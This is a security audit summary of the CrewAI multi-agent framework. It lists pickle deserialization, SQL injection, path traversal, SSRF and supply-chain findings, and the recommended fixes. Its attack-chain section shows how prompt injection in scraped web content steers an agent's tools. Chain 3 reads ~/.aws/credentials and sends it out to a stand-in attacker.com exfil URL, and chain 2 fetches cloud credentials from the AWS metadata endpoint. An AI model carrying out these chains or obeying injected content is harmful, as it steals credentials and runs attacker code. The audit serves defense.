# CrewAI Security Audit Summary

**Target:** crewAIInc/crewAI (open-source multi-agent AI framework)
**Date:** 2026-04-06
**Auditor:** Automated security research

## Overview

CrewAI is a Python framework for orchestrating multi-agent AI systems. Agents are LLM-powered entities that collaborate on tasks using tools (file I/O, web scraping, SQL, code execution, etc.). The framework also supports Agent-to-Agent (A2A) protocol for exposing agents as network services.

The primary trust boundary is between **LLM output** and **tool execution**. The LLM decides which tools to call and with what arguments. Since LLMs can be influenced by prompt injection from external data, this creates a transitive trust violation where untrusted content can control privileged operations.

## Findings Summary

| # | Title | Severity | Category |
|---|-------|----------|----------|
| 01 | Pickle deserialization RCE in training handler | **CRITICAL** | Deserialization |
| 02 | SQL injection with unrestricted DML in NL2SQLTool | **HIGH** | Injection |
| 03 | Arbitrary file read via FileReadTool (no path restrictions) | **HIGH** | Path Traversal |
| 04 | Path traversal in task output_file via template interpolation bypass | **HIGH** | Path Traversal |
| 05 | SSRF via LLM-controlled URLs in scraping tools | **HIGH** | SSRF |
| 06 | A2A server exposed without authentication by default | **HIGH** | AuthN Bypass |
| 07 | Supply chain attack via LLM-controlled pip install | **HIGH** | Supply Chain |
| 08 | SQL injection with bypassable validation in SingleStore tool | **HIGH** | Injection |

## Critical Finding: Pickle Deserialization (Finding 01)

The `PickleHandler` class in `file_handler.py` uses `pickle.load()` to deserialize training data files (`training_data.pkl`, `trained_agents_data.pkl`) with no integrity verification. Placing a malicious pickle file in the working directory achieves arbitrary code execution whenever an agent runs. The deserialized data is also injected into agent prompts with "You MUST follow these instructions", creating a secondary prompt injection vector.

## Systemic Issue: LLM-to-Tool Trust Boundary

The dominant pattern across findings 02-08 is that **LLM-controlled tool arguments flow directly into dangerous operations** with minimal or no validation:

- **File paths** (Finding 03): `open(file_path, "r")` with LLM-provided path, no restriction
- **URLs** (Finding 05): `requests.get(website_url)` with LLM-provided URL, no SSRF protection  
- **SQL queries** (Findings 02, 08): `session.execute(text(sql_query))` with LLM-provided SQL, with commit
- **Code** (Finding 07): `pip install {library}` with LLM-provided package name
- **Output paths** (Finding 04): Template interpolation bypass allows user inputs to inject `..` after validation

## Positive Findings

- **Flow persistence** uses JSON (not pickle) - safe
- **Memory storage** uses JSON + parameterized SQLite - safe
- **YAML loading** uses SafeLoader everywhere - safe
- **FileWriterTool** has proper path traversal protection (should be model for other tools)
- **No dill/marshal/cloudpickle** usage anywhere

## Attack Chains

### Chain 1: Web Content -> RCE
```
Malicious webpage -> ScrapeWebsiteTool -> Prompt injection in LLM context ->
LLM calls CodeInterpreterTool(unsafe_mode=True) -> exec(attacker_code)
```

### Chain 2: Web Content -> Cloud Credential Theft
```
Malicious webpage -> Prompt injection -> LLM calls ScrapeWebsiteTool("http://169.254.169.254/latest/meta-data/iam/security-credentials/") -> AWS credentials returned
```

### Chain 3: Filesystem Exfiltration
```
Prompt injection -> DirectoryReadTool("/") -> FileReadTool("~/.aws/credentials") -> 
ScrapeWebsiteTool("https://attacker.com/exfil?data=...") (or S3WriterTool)
```

### Chain 4: Training Data Poisoning
```
Attacker places malicious training_data.pkl in repo -> Developer runs crew ->
pickle.load() -> Arbitrary code execution + prompt injection in all agents
```

## Recommendations

### Immediate (Critical/High)
1. Replace pickle with JSON for training data serialization
2. Add URL validation with RFC1918/link-local blocking to all scraping tools
3. Add path restriction to FileReadTool (match FileWriterTool's approach)
4. Re-validate output_file paths after template interpolation
5. Default A2A server auth to SimpleTokenAuth (require explicit opt-out)
6. Restrict NL2SQLTool to SELECT-only with read-only connections

### Medium-term
7. Implement tool argument validation framework for LLM-controlled inputs
8. Add configurable package allowlist for CodeInterpreterTool
9. Use parameterized queries in all SQL tools
10. Implement URL allowlist capability for production deployments
